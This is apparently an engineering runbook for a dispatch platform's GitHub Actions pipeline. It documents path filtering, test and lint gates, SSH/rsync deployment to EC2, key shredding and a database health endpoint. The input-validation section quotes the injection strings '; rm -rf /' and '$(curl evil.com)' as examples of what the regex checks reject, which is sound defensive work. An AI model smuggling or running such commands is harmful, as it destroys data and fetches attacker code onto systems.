# HireD Engineering Operations — CI/CD Pipeline, Automated Delivery & Operations Runbook

| Metadata Attribute | Specification Detail |
| :--- | :--- |
| **Document ID** | `DOC-OPS-011` |
| **Title** | Continuous Integration, Automated EC2 Delivery & Production Operations Runbook |
| **Version** | `1.1.0` |
| **Status** | `Approved & Enforced` |
| **Target Audience** | DevOps Engineers, Backend Engineers, Frontend Engineers, Mobile Engineers, QA Engineers, SREs, Systems Architects |
| **Classification** | Canonical Operations & Delivery Specification |
| **Owner (Role)** | Lead DevOps & Infrastructure Architect |
| **Review Cycle** | Bi-Weekly / Pre-Deployment Release Audit |
| **Last Updated** | 29 October 2026 |
| **Source Implementations** | [`deploy.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml), [`docker-compose.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/docker-compose.yml), [`app.ts`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/src/app.ts), [`prisma.ts`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/src/shared/database/prisma.ts), [`backend/package.json`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/package.json), [`admin-panel/package.json`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/admin-panel/package.json), [`b2b-portal/package.json`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/b2b-portal/package.json), [`driver_app/pubspec.yaml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/driver_app/pubspec.yaml) |
| **Cross-References** | [`docs/ci-cd/README.md`](file:///c:/Users/FAYAS/Desktop/Buildathon/docs/ci-cd/README.md), [`docs/standards/git-hygiene-and-standards.md`](file:///c:/Users/FAYAS/Desktop/Buildathon/docs/standards/git-hygiene-and-standards.md), [`docs/standards/validation-report.md`](file:///c:/Users/FAYAS/Desktop/Buildathon/docs/standards/validation-report.md), [`docs/architecture/system-architecture.md`](file:///c:/Users/FAYAS/Desktop/Buildathon/docs/architecture/system-architecture.md) |

---

## 1. Executive Summary & Plain-English Mental Models

### 1.1 The Purpose & Scope of This Specification
The HireD platform provides mission-critical B2B corporate fleet dispatch, on-demand driver assignment, and financial settlement across enterprise clients and verified drivers. When corporate clients schedule logistics runs or dispatch urgent cargo, any system downtime, migration drift, or half-applied software release directly leads to delayed deliveries, corrupted wallet balances, and contractual service-level agreement (SLA) penalties.

To guarantee zero-defect releases and continuous availability, software cannot be deployed using ad-hoc terminal sessions, manual FTP transfers, or unverified script executions. Every single commit pushed to the repository must undergo algorithmic verification, strict path filtering, automated multi-layered quality gates, and secure, idempotent remote synchronization.

This document serves as the **Canonical Engineering Runbook and Operational Specification** for the HireD Continuous Integration and Continuous Deployment (CI/CD) ecosystem. It formalizes the architecture defined in [`.github/workflows/deploy.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml), details every automated validation lane, explains the fail-closed deployment mechanics to Amazon EC2, and provides copy-pasteable emergency operational procedures for incident response, key rotation, and disaster recovery.

> [!IMPORTANT]
> The automated delivery pipeline enforces a strict zero-tolerance policy. If a single TypeScript type check fails, if any one of the 118 Vitest test suites (2,390 tests) fails, if a database migration lock is missing, or if the post-deployment loopback health probe does not return HTTP 200 within 30 seconds, the deployment terminates immediately and triggers an alert.

---

### 1.2 Plain-English Mental Models

To make these advanced DevOps workflows universally understandable across engineering disciplines, product management, and business leadership, we model our delivery systems using four intuitive real-world analogies:

```mermaid
flowchart TD
    subgraph Mental_Models["HireD Delivery Mental Models"]
        MM1["1. The Automobile Inspection Line<br/>(CI: Types, Tests, Lint, Build)"] --> MM2["2. The Railroad Track Switch<br/>(Path Filtering & Change Detection)"]
        MM2 --> MM3["3. The High-Speed Conveyor Belt<br/>(Automated EC2 Delivery & Sync)"]
        MM3 --> MM4["4. The Emergency Handbrake<br/>(Healthcheck Probe & Rollback)"]
    end
```

#### Mental Model 1: The Automobile Safety Inspection Line (*Continuous Integration*)
Before a commercial motor vehicle is licensed to drive on public freight highways, it must enter a multi-point government safety inspection facility. The inspectors do not merely turn the ignition key; they systematically inspect the brake calipers (static type-checking via `tsc --noEmit`), test the emissions filter (code linting via `eslint` and `oxlint`), execute dynamic collision and obstacle simulations (118 automated test suites covering 2,390 tests via `vitest run --pool=forks`), and verify overall structural chassis rigidity (compilation via `npm run build`). If even one brake pad is worn or an indicator light fails, the vehicle fails inspection and is immediately barred from public streets.

In HireD, code is never allowed into the live environment based on developer optimism. Every pull request and release commit must pass the entire automated inspection line in a sterile, isolated container before it is permitted anywhere near the production server.

#### Mental Model 2: The Railroad Track Switch (*Path Filtering*)
A busy central train station handles passenger trains, heavy freight trains, and light maintenance carts. The switchyard operator does not route every single maintenance cart through the passenger platforms or force freight trains through commuter tunnels. Instead, automated track switches inspect the train type and route it exclusively along the track designated for its cargo.

In our monorepo, backend services, React administrative portals, and customer B2B portals live in adjacent directories. If an engineer modifies only a React button component in the `admin-panel/` directory, the pipeline's path filter recognizes that no database schemas or server business logic were touched. It automatically bypasses the 15-minute backend container setup, saving runner hours and preventing unnecessary server restarts on EC2.

#### Mental Model 3: The High-Speed Conveyor Belt (*Automated EC2 Delivery*)
In a modern fulfillment warehouse, packages move along an automated conveyor belt. Robotic scanners verify the shipping label barcode, apply tamper-evident seals, and load the cargo directly into delivery trucks. No worker manually repacks boxes or types destination coordinates by hand.

Our automated deployment stage acts as this conveyor belt. Once code clears every quality gate, the pipeline verifies environment credentials, spins up a temporary cryptographic key, executes an optimized delta synchronization (`rsync`), provisions database containers, applies Prisma database migrations, runs seed verification, and restarts the operating system daemon (`systemd`) without requiring manual SSH intervention from any developer.

#### Mental Model 4: The Emergency Handbrake (*Healthcheck Probe & Rollback*)
High-speed passenger trains are equipped with automated magnetic emergency brakes. If the train accelerates toward an unswitched track or if onboard diagnostic monitoring detects a drop in pneumatic pressure, the emergency handbrake engages automatically to bring the train to a complete stop before a derailment can occur.

In HireD, restarting the backend service is not the end of the deployment. The pipeline immediately executes a 6-attempt loopback health probe against `http://127.0.0.1:3000/health`. If the database fails to respond to `SELECT 1` or the Node.js process crashes, the pipeline engages the emergency handbrake, prints system daemon error diagnostics, and halts the release so on-call engineers can intervene.

---

### 1.3 Universal Plain-Language Operations Glossary

The following table provides unambiguous definitions and practical analogies for technical terms utilized throughout our operations and delivery pipeline:

| Technical Term | Plain-English Definition | Real-World Analogy |
| :--- | :--- | :--- |
| **Runner** | A dedicated virtual or physical computer that picks up automated GitHub Actions workflow jobs and executes their shell commands. | A certified factory mechanic who reads an instruction manual and performs each assembly step. |
| **Path Filtering** | An automated inspection step that checks which specific files were modified in a commit and triggers only the jobs relevant to those files. | An automated freight weighbridge that routes light commercial delivery vans to Bay A and heavy multi-axle freight haulers to Bay B. |
| **Self-Hosted Runner** | A server owned and managed by the HireD infrastructure team that runs inside our private network rather than GitHub's shared cloud. | A private testing laboratory owned by the enterprise rather than a public shared testing facility. |
| **Service Container** | A temporary Docker container spun up by the CI runner alongside your tests to provide live dependencies (such as PostgreSQL 16) during the test run. | A portable diesel generator wheeled into a construction site to supply power while building the foundation. |
| **Idempotent Deployment** | A deployment procedure designed so that executing it multiple times produces the exact same stable outcome without duplicated records or side effects. | Pressing an elevator call button ten times—the elevator still arrives at your floor exactly once. |
| **systemd Service** | The standard Linux background supervisor responsible for starting, monitoring, logging, and automatically restarting the backend server process. | A vigilant building superintendent who ensures the boiler remains lit and restarts it if the flame blows out. |
| **Loopback Health Probe** | An internal HTTP request sent directly to `127.0.0.1` (the server talking to itself) to verify that the app and database are healthy before declaring success. | A master technician performing pre-departure diagnostic checks on the vehicle engine and braking system before rolling out of the depot. |
| **Forward Migration** | The software practice where database changes are strictly additive and non-breaking, allowing old and new application code to coexist safely. | Upgrading household wall outlets to 3-prong grounded sockets—new 3-prong plugs work, and older 2-prong plugs still fit. |
| **Zero-Downtime Rollback** | The ability to restore the application to its previous working state instantly without causing outages or dropped connections for active users. | A commercial heavy freight hauler equipped with dual pneumatic braking circuits—if pressure in the primary service reservoir fluctuates, the secondary pneumatic circuit engages seamlessly without stopping cargo movement or causing loss of vehicle control. |

---

## 2. Architectural Pipeline Topography & Workflow Mechanics

### 2.1 Workflow Metadata & Runtime Specifications
The canonical pipeline is implemented in [`.github/workflows/deploy.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml). It governs all automated testing and delivery across the HireD server ecosystem.

- **Workflow Name:** `CI and deploy`
- **Source Configuration:** [`.github/workflows/deploy.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml) (363 lines of hardened YAML)
- **Active Triggers:**
  - `pull_request` targeting the `develop` integration branch.
  - `push` targeting `develop`, `chore/ci-deploy-hardening`, and `fix/seed-driver-phone-upsert`.
- **Security Permissions (Least Privilege):**
  - `contents: read` — Allows read-only access to repository source files.
  - `pull-requests: read` — Allows reading pull request metadata for path filtering.
  - *No write permissions are granted to the runner token.*
- **Concurrency Control:**
  - `group: ci-deploy-${{ github.workflow }}-${{ github.ref }}`
  - `cancel-in-progress: ${{ github.event_name == 'pull_request' }}`
  - *Operational Behavior:* When a developer pushes a new commit to an active PR, any active running CI test runs on earlier commits in that branch are canceled immediately, preventing runner queue congestion. Push events to release branches are queued and run sequentially.
- **Default Runtimes:**
  - Node.js Version: `24.x` (Pinned via `env.NODE_VERSION: "24"`)
  - Execution Architecture: `[self-hosted, Linux, X64]`

---

### 2.2 Master Pipeline Flowchart

The following diagram illustrates the complete execution lifecycle across the **5 canonical jobs** defined in [`deploy.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml), from Git trigger to healthchecked EC2 server restart:

```mermaid
flowchart TD
    Trigger(["Git Event: push / pull_request<br/>(branches: develop, chore/ci-deploy-hardening, fix/seed-driver-phone-upsert)"]) --> Job1["Job 1: Detect Changed Areas (changes)<br/>uses: dorny/paths-filter@v4.0.3"]
    
    subgraph Parallel_Quality_Gates["Parallel Quality Gates (Jobs 2 - 4)"]
        Job1 -->|"backend/** OR docker-compose.yml"| Job2["Job 2: Verify Backend (verify-backend)<br/>• services: postgres:16 container (port 5432)<br/>• npm ci --prefer-offline<br/>• prisma generate & migrate deploy<br/>• 118 Vitest test suites (2,390 tests via forks)<br/>• npm run lint (tsc --noEmit)<br/>• npm run build (tsc -p tsconfig.build.json)"]
        Job1 -->|"b2b-portal/**"| Job3["Job 3: Verify B2B Portal (verify-b2b)<br/>• npm ci --prefer-offline<br/>• npm run lint (oxlint Rust linter)<br/>• npm run build (tsc -b && vite build)"]
        Job1 -->|"admin-panel/**"| Job4["Job 4: Verify Admin Panel (verify-admin)<br/>• npm ci --prefer-offline<br/>• npm run test (vitest React components + MSW)<br/>• npm run lint (eslint .)<br/>• npm run build (tsc -b && vite build)"]
    end

    Job2 --> DeployGate{"Job 5 Condition Gate (deploy)<br/>• Event == push?<br/>• Branch == develop / hardening?<br/>• deploy output == true?<br/>• verify-backend == success?<br/>• verify-b2b == success or skipped?<br/>• verify-admin == success or skipped?"}
    Job3 --> DeployGate
    Job4 --> DeployGate

    DeployGate -- "NO (PR or Gate Failed)" --> ExitHalt(["Pipeline Finished / Release Halted"])

    DeployGate -- "YES (Release Criteria Met)" --> Job5["Job 5: Deploy to Development EC2 (deploy)"]

    subgraph EC2_Delivery_Steps["EC2 Delivery Execution (Job 5 Steps)"]
        Job5 --> Step1["Step 1: Validate Configuration<br/>• POSIX regex check HOST, USER, PATH, SERVICE<br/>• Enforce 127.0.0.1 loopback healthcheck URL"]
        Step1 --> Step2["Step 2: Configure Ephemeral SSH<br/>• $RUNNER_TEMP/codecrew-ssh (chmod 700)<br/>• Write id_ed25519 & known_hosts (chmod 600)"]
        Step2 --> Step3["Step 3: Synchronize Release Files<br/>• Assert backend/prisma/migrations NOT empty<br/>• rsync -az --delete (exclude .git, .env, node_modules)"]
        Step3 --> Step4["Step 4: Remote Host Execution (bash -s)<br/>• trap report_failure ERR<br/>• docker compose up -d (postgres:18 on :5433)<br/>• Check package-lock.sha256 cache<br/>• npm ci (only if package-lock changed)<br/>• prisma generate & npm run build<br/>• npx prisma migrate deploy & seed<br/>• sudo systemctl restart codecrew"]
        Step4 --> Step5["Step 5: Loopback Health Probe<br/>• 6 attempts x 5s polling interval (30s window)<br/>• curl http://127.0.0.1:3000/health<br/>• Verify HTTP 200 & database CONNECTED"]
        Step5 --> Step6["Step 6: Ephemeral Key Destruction<br/>• shred -u $RUNNER_TEMP private keys<br/>• rm -rf temporary SSH directory"]
    end

    Step5 -- "HTTP 200 UP" --> DeploySuccess(["Deployment Success (Server Online)"])
    Step5 -- "HTTP 503 / Timeout" --> RollbackTrigger(["Deployment Failed: Dump Logs & Halt"])
    Step6 --> DeploySuccess
    Step6 --> RollbackTrigger
```

---

### 2.3 Decoupled Mobile Client Architecture (`driver_app`)

The HireD mobile application for commercial fleet drivers lives in [`driver_app/`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/driver_app). It manages driver dispatch acceptance, live GPS location tracking, pickup/delivery OTP verification, and emergency alerts.

> [!NOTE]
> **Why Mobile CI is Decoupled from `deploy.yml`:**
> The server deployment workflow [`deploy.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml) intentionally contains exactly **5 jobs** (`changes`, `verify-backend`, `verify-b2b`, `verify-admin`, `deploy`) and does NOT compile mobile artifacts.
> 
> Compiling Flutter Android APKs and iOS App Bundles requires massive SDK footprints (Android NDK, Gradle daemons, Xcode build tools) and consumes 12–25 minutes of build time. Coupling mobile compilation to backend deployments would severely degrade server release agility.
> 
> Therefore, **Driver Mobile App quality gates are executed locally by mobile engineers via git pre-push hooks and in dedicated mobile CI pipelines**. This architectural boundary keeps the EC2 server delivery pipeline lean, ultra-fast (deploying in under 3 minutes), and strictly focused on server-side runtime availability.

```mermaid
flowchart LR
    subgraph Server_Delivery_Pipeline["Server Delivery Pipeline (.github/workflows/deploy.yml)"]
        direction TB
        S1["paths-filter (changes)"] --> S2["verify-backend (postgres:16)"]
        S1 --> S3["verify-b2b (oxlint, build)"]
        S1 --> S4["verify-admin (vitest, build)"]
        S2 & S3 & S4 --> S5["deploy to EC2 (systemd, loopback probe)"]
    end

    subgraph Mobile_Quality_Gates["Decoupled Mobile Delivery (Local & Mobile CI)"]
        direction TB
        M1["flutter pub get"] --> M2["flutter analyze --fatal-warnings"]
        M2 --> M3["flutter test (widget & unit)"]
        M3 --> M4["flutter build apk / appbundle"]
    end
```

---

### 2.4 Multi-Environment Topography Matrix

HireD utilizes distinct environment configurations across local developer machines, ephemeral CI runners, and the persistent AWS EC2 host. The following matrix contrasts their structural differences:

| Architectural Component | Local Developer Machine | CI Runner Service Container | Development AWS EC2 Host |
| :--- | :--- | :--- | :--- |
| **Operating System** | Windows 11 / macOS / Ubuntu | Self-Hosted Linux x64 (Ubuntu) | AWS Linux / Ubuntu 24.04 LTS |
| **Database Engine** | Docker [`postgres:18`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/docker-compose.yml#L3) | Docker [`postgres:16`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/.github/workflows/deploy.yml#L65) | Docker [`postgres:18`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/docker-compose.yml#L3) |
| **Database Host & Port** | `127.0.0.1:5433` (mapped from 5432) | `localhost:5432` (direct bridge) | `127.0.0.1:5433` (mapped from 5432) |
| **Database Name** | `hired` | `codecrew_test` | `hired` |
| **Database Credentials** | User: `hired`, Pass: Local `.env` | User: `postgres`, Pass: `postgres` | User: `hired`, Pass: Stored in EC2 `.env` |
| **Storage Persistence** | Named volume `postgres_data` | Ephemeral Container Memory | Named volume `postgres_data` (EC2 EBS) |
| **Node.js Runtime** | Node 24.x (via local nvm / fnm) | Node 24.x (`actions/setup-node`) | Node 24.x (via system nvm) |
| **Process Management** | `tsx watch src/server.ts` | Process terminated after tests | `systemd` unit `codecrew.service` |
| **Memory Constraint** | Workstation RAM (16–64 GB) | Runner RAM (8–16 GB) | AWS t3.small / t3.medium (`512MB` max heap) |
| **Health Verification** | Manual curl / browser testing | Unit & Integration Test Assertions | Loopback curl `http://127.0.0.1:3000/health` |

---

## 3. Deep-Dive Pipeline Stages (The 5 Pipeline Jobs)

### 3.1 Job 1: Path Filtering & Monorepo Optimization (`changes`)

Monorepo architectures can suffer from excessively long build times if every minor documentation or styling change triggers a full backend test suite. The `changes` job leverages `dorny/paths-filter@ceb8a2b8f2d89434be7ff52d3de7ec3738c5cc9d` (v4.0.3) to calculate Git diffs between the incoming commit and the base branch:

```yaml
# Source: .github/workflows/deploy.yml lines 37-56
- name: Detect changed areas
  id: filter
  uses: dorny/paths-filter@ceb8a2b8f2d89434be7ff52d3de7ec3738c5cc9d # v4.0.3
  with:
    filters: |
      backend:
        - 'backend/**'
        - 'docker-compose.yml'
        - '.github/workflows/deploy.yml'
      b2b:
        - 'b2b-portal/**'
        - '.github/workflows/deploy.yml'
      admin:
        - 'admin-panel/**'
        - '.github/workflows/deploy.yml'
      deploy:
        - 'backend/**'
        - 'docker-compose.yml'
        - '.github/workflows/deploy.yml'
```

#### Filter Mechanics & Rule Mapping
1. **`backend` Filter:** Evaluates to `true` if any file within `backend/**`, the root [`docker-compose.yml`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/docker-compose.yml), or the workflow file itself changes. Triggers `verify-backend`.
2. **`b2b` Filter:** Evaluates to `true` if any file in `b2b-portal/**` or the workflow changes. Triggers `verify-b2b`.
3. **`admin` Filter:** Evaluates to `true` if any file in `admin-panel/**` or the workflow changes. Triggers `verify-admin`.
4. **`deploy` Filter:** Evaluates to `true` if backend code, Docker orchestration, or deployment scripts are modified. Controls whether the `deploy` job executes.

*Efficiency Gain:* If a developer submits a PR updating only B2B portal styling, the backend verification (which takes up to 15 minutes) is skipped entirely. This eliminates queue bottlenecks for the engineering organization.

---

### 3.2 Job 2: Backend Quality Gate (`verify-backend`)

The `verify-backend` job ensures that no broken database migrations, regression bugs, or type discrepancies reach the codebase.

```mermaid
flowchart LR
    Start(["Job Triggered"]) --> SpinDB["Spin Up postgres:16<br/>Healthcheck: pg_isready"]
    SpinDB --> SetupNode["Setup Node.js 24<br/>Cache backend/package-lock.json"]
    SetupNode --> NpmCI["npm ci --prefer-offline"]
    NpmCI --> PrismaGen["npm run prisma:generate"]
    PrismaGen --> MigrateDeploy["npx prisma migrate deploy"]
    MigrateDeploy --> RunTests["npm run test<br/>(118 test files, 2,390 tests via forks)"]
    RunTests --> LintCheck["npm run lint<br/>(tsc --noEmit)"]
    LintCheck --> BuildJS["npm run build<br/>(tsc -p tsconfig.build.json)"]
    BuildJS --> GateSuccess(["Backend Gate Passed (0 Errors)"])
```

#### Detailed Step Execution
1. **Isolated Database Provisioning:** A dedicated PostgreSQL 16 service container is launched on `localhost:5432` with healthcheck verification:
   ```yaml
   services:
     postgres:
       image: postgres:16
       ports:
         - 5432:5432
       env:
         POSTGRES_USER: postgres
         POSTGRES_PASSWORD: postgres
         POSTGRES_DB: codecrew_test
       options: >-
         --health-cmd "pg_isready -U postgres -d codecrew_test"
         --health-interval 5s
         --health-timeout 5s
         --health-retries 10
   ```
2. **Deterministic Dependency Installation:**
   `npm ci --prefer-offline --no-audit --fund=false` installs the exact package tree defined in [`backend/package-lock.json`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/package-lock.json) without downloading unwanted audit advisories or unnecessary network payloads.
3. **Prisma Client Generation:**
   `npm run prisma:generate` parses [`backend/prisma/schema.prisma`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/prisma/schema.prisma) and generates strongly-typed TypeScript models in `node_modules/@prisma/client`.
4. **Automated Migration Application:**
   `npx prisma migrate deploy` executes every unapplied SQL migration script in [`backend/prisma/migrations/`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/prisma/migrations) against the containerized `codecrew_test` database.
5. **Adversarial Test Suite Execution:**
   `npm run test` maps directly to `vitest run --pool=forks`. Vitest executes all **118 test files (2,390 tests)** in dedicated child process forks, ensuring total memory isolation, zero test cross-contamination, and clean database state transitions across auth, driver onboarding, live GPS location tracking, dispatch, and financial wallet operations.
6. **Zero-Tolerance Type Check & Static Analysis:**
   `npm run lint` executes `tsc --noEmit`. Any loose `any` casting, missing property access, or invalid return type crashes the build immediately.
7. **Production Build Generation:**
   `npm run build` executes `tsc -p tsconfig.build.json`, compiling the TypeScript codebase into optimized CommonJS/ESM modules in the `dist/` distribution folder.

---

### 3.3 Job 3: B2B Portal Quality Gate (`verify-b2b`)

- **Working Directory:** `b2b-portal/`
- **Dependency Install:** `npm ci --prefer-offline --no-audit --fund=false` with cache key mapped to `b2b-portal/package-lock.json`.
- **High-Speed Linting:** `npm run lint` invokes `oxlint`, an ultra-fast Rust-based linter that scans all TSX and TypeScript files for syntax errors and common anti-patterns in milliseconds.
- **Production Build:** `npm run build` runs `tsc -b && vite build`, validating bundle chunk sizes and emitting distribution assets.

---

### 3.4 Job 4: Admin Panel Quality Gate (`verify-admin`)

- **Working Directory:** `admin-panel/`
- **Dependency Install:** `npm ci --prefer-offline --no-audit --fund=false` with cache key mapped to `admin-panel/package-lock.json`.
- **Component Testing:** `npm run test` invokes `vitest run`, testing React 19 UI components against mock API handlers using Mock Service Worker (MSW) and React Testing Library.
- **Linting:** `npm run lint` invokes `eslint .` using the ESLint 10 flat configuration with `typescript-eslint`, `eslint-plugin-react-hooks`, and `eslint-plugin-react-refresh`.
- **Production Build:** `npm run build` runs `tsc -b && vite build`, bundling assets into static HTML, CSS, and JS artifacts.

---

### 3.5 Decoupled Mobile App Quality Gates (Driver Flutter Application)

While excluded from the server EC2 delivery pipeline to preserve build speed, the Driver Mobile App quality gates must be executed locally prior to pushing code:

```bash
# 1. Dependency Resolution
cd driver_app
flutter pub get

# 2. Static Code Analysis (Zero Warnings Policy)
flutter analyze --fatal-infos --fatal-warnings

# 3. Unit & Widget Test Suite Execution
flutter test --coverage

# 4. Release Packaging Verification
flutter build apk --release --target-platform android-arm64
flutter build appbundle --release
```

*Key Mobile Invariants:*
- All Dart code must conform to strict rules in `analysis_options.yaml`.
- Secure storage routines utilizing `flutter_secure_storage` must pass unit tests with simulated secure keystore fakes.
- Functional business logic modeled via `fpdart` (`Either<Failure, Success>`) must maintain 100% test branch coverage.

---

### 3.6 Job 5: EC2 Deployment & Zero-Downtime Delivery (`deploy`)

When all quality gates succeed on an authorized release branch (`develop`, `chore/ci-deploy-hardening`, or `fix/seed-driver-phone-upsert`), the `deploy` job executes. This job performs hardened remote synchronization directly to the AWS EC2 instance.

```mermaid
sequenceDiagram
    autonumber
    participant CI as GitHub Runner (Linux x64)
    participant SSH as SSH Subsystem
    participant Host as AWS EC2 Host
    participant Docker as Docker Daemon (PostgreSQL 18)
    participant Systemd as systemd (codecrew.service)
    participant Health as Healthcheck (127.0.0.1:3000)

    CI->>CI: Validate Regex & Parameters
    CI->>CI: Write Ephemeral SSH Keys (chmod 600)
    CI->>CI: Pre-deployment check: Assert prisma/migrations NOT empty
    CI->>SSH: rsync -az --delete (exclude .git, .env, node_modules)
    SSH->>Host: Synchronize workspace to /home/ubuntu/codecrew
    CI->>SSH: Execute Remote Script (bash -s)
    Host->>Host: trap report_failure ERR
    Host->>Docker: docker compose up -d --wait --wait-timeout 60
    Docker-->>Host: postgres:18 healthy on 127.0.0.1:5433
    Host->>Host: Verify package-lock.sha256 cache
    Host->>Host: npm run prisma:generate && npm run build
    Host->>Docker: npx prisma migrate deploy
    Docker-->>Host: Migrations applied
    Host->>Docker: NODE_ENV=development npm run prisma:seed
    Docker-->>Host: Seed records upserted
    Host->>Systemd: sudo systemctl restart codecrew
    Systemd-->>Host: Service restarted
    loop Polling (6 Attempts x 5s)
        Host->>Health: curl http://127.0.0.1:3000/health
        Health-->>Host: 200 OK {"status":"UP"}
    end
    CI->>CI: shred -u $RUNNER_TEMP/codecrew-ssh/*
    CI-->>CI: Deployment Finished (Success)
```

#### Step-by-Step Security & Delivery Controls

#### 1. Parameter Validation & Injection Immunization
Before opening any network connections, the deployment script uses strict POSIX regular expressions to validate every secret and configuration variable:
```bash
# Source: .github/workflows/deploy.yml lines 226-234
[[ "$HOST" =~ ^[a-zA-Z0-9._-]+$ ]] || { echo "EC2_HOST has an invalid format"; exit 1; }
[[ "$DEPLOY_USER" =~ ^[a-z_][a-z0-9_-]*$ ]] || { echo "EC2_USER has an invalid format"; exit 1; }
[[ "$DEPLOY_PATH" =~ ^/[a-zA-Z0-9._/-]+$ ]] || { echo "EC2_DEPLOY_PATH must be an absolute path"; exit 1; }
[[ "$SERVICE_NAME" =~ ^[a-zA-Z0-9_.@-]+$ ]] || { echo "EC2_SERVICE_NAME has an invalid format"; exit 1; }
healthcheck_pattern='^http://127\.0\.0\.1:[0-9]+/[a-zA-Z0-9._/?=&-]*$'
[[ "$HEALTHCHECK_URL" =~ $healthcheck_pattern ]] || {
  echo "EC2_HEALTHCHECK_URL must use loopback HTTP"
  exit 1
}
```
*Why this matters:* If a malicious actor compromises a GitHub secret or repository variable and injects shell characters (e.g. `; rm -rf /` or `$(curl evil.com)`), the regex assertion immediately rejects the string and aborts the pipeline.

#### 2. Ephemeral SSH Key Injection
Rather than storing permanent SSH credentials in shared runner directories, the pipeline generates an isolated, temporary directory under `$RUNNER_TEMP/codecrew-ssh` with strict `700` directory permissions and `600` file permissions:
```bash
# Source: .github/workflows/deploy.yml lines 244-249
ssh_dir="$RUNNER_TEMP/codecrew-ssh"
install -m 700 -d "$ssh_dir"
printf '%s
' "$SSH_KEY" > "$ssh_dir/id_ed25519"
printf '%s
' "$SSH_KNOWN_HOSTS" > "$ssh_dir/known_hosts"
chmod 600 "$ssh_dir/id_ed25519" "$ssh_dir/known_hosts"
printf 'SSH_DIR=%s
' "$ssh_dir" >> "$GITHUB_ENV"
```

#### 3. Migration Safety Guard & Delta Synchronization (`rsync`)
Accidentally synchronizing an empty migrations directory would wipe out historical database tracking. The workflow executes an explicit pre-deployment guard:
```bash
# Source: .github/workflows/deploy.yml lines 258-265
test -d backend/prisma/migrations
test -f backend/prisma/schema.prisma
test -f backend/prisma/migrations/migration_lock.toml
migration_count=$(find backend/prisma/migrations -mindepth 1 -maxdepth 1 -type d | wc -l)
if [ "$migration_count" -eq 0 ]; then
  echo "Error: backend/prisma/migrations is empty! Aborting deployment to prevent wiping migrations on EC2."
  exit 1
fi
```
Once verified, `rsync` synchronizes the workspace. It explicitly excludes `.git/`, `.github/`, `node_modules/`, and critically all `.env` files, ensuring that server secrets on EC2 are never overwritten by deployment payloads:
```bash
# Source: .github/workflows/deploy.yml lines 267-275
rsync -az --delete \
  --exclude '.git/' \
  --exclude '.github/' \
  --exclude 'graphify-out/' \
  --exclude 'node_modules/' \
  --exclude '.env' \
  --exclude '*/.env' \
  -e "ssh -i $SSH_DIR/id_ed25519 -o IdentitiesOnly=yes -o StrictHostKeyChecking=yes -o UserKnownHostsFile=$SSH_DIR/known_hosts" \
  ./ "$DEPLOY_USER@$HOST:$DEPLOY_PATH/"
```

#### 4. Remote Execution & Memory-Bounded Build
The runner connects via SSH and executes a self-contained remote script inside `bash -s`. It activates the server's Node 24 runtime, limits Node's V8 garbage collector heap to `512MB` (preventing AWS t3.small memory starvation), boots Docker Compose, and checks dependency checksums:
```bash
# Remote Host Script excerpt (.github/workflows/deploy.yml lines 293-349)
set -Eeuo pipefail
export NODE_OPTIONS="--max-old-space-size=512"

# 1. Start PostgreSQL 18 container
sudo docker compose --env-file .env up -d --wait --wait-timeout 60

# 2. Checksum-based npm cache verification
cd backend
if [ ! -f node_modules/.codecrew-package-lock.sha256 ] ||
   ! sha256sum --check --status node_modules/.codecrew-package-lock.sha256; then
  npm ci --prefer-offline --no-audit --fund=false
  sha256sum package-lock.json > node_modules/.codecrew-package-lock.sha256
fi

# 3. Compile, migrate, and seed
npm run prisma:generate
npm run build
npx prisma migrate deploy
NODE_ENV=development npm run prisma:seed

# 4. Restart systemd daemon
sudo systemctl restart "$service_name"
```

#### 5. Ephemeral Key Shredding
Regardless of whether the deployment succeeds, fails, or is canceled, the `always()` teardown step wipes and shreds the private keys:
```bash
# Source: .github/workflows/deploy.yml lines 351-363
- name: Remove temporary SSH credentials
  if: always()
  shell: bash
  run: |
    ssh_dir="${SSH_DIR:-$RUNNER_TEMP/codecrew-ssh}"
    if [ -d "$ssh_dir" ]; then
      if command -v shred >/dev/null; then
        find "$ssh_dir" -type f -exec shred -u {} \; 2>/dev/null || true
      fi
      find "$ssh_dir" -type f -delete 2>/dev/null || true
      rmdir "$ssh_dir" 2>/dev/null || true
    fi
```
*Security Value:* `shred -u` overwrites the private key file multiple times with random bit patterns on the disk before unlinking, making forensic file recovery impossible on self-hosted runner drives.

---

## 4. Healthcheck Probe & Liveness Verification

### 4.1 The Endpoint Implementation
The backend exposes a lightweight, zero-dependency health check route defined in [`backend/src/app.ts`](file:///c:/Users/FAYAS/Desktop/Buildathon/CodeCrew/backend/src/app.ts#L170-L183). It does not simply return a static string; it tests active database connectivity via Prisma:

```typescript
// Source: backend/src/app.ts lines 170-183
app.get('/health', async (_req: Request, res: Response) => {
  const isDbAlive = await prismaService.healthCheck();
  const statusCode = isDbAlive ? 200 : 503;

  return res.status(statusCode).json({
    status: isDbAlive ? 'UP' : 'DOWN',
    timestamp: new Date().toISOString(),
    services: {
      database: isDbAlive ? 'CONNECTED' : 'DISCONNECTED',
    },
    environment: env.NODE_ENV,
    uptimeSeconds: Math.floor(process.uptime()),
  });
});
```

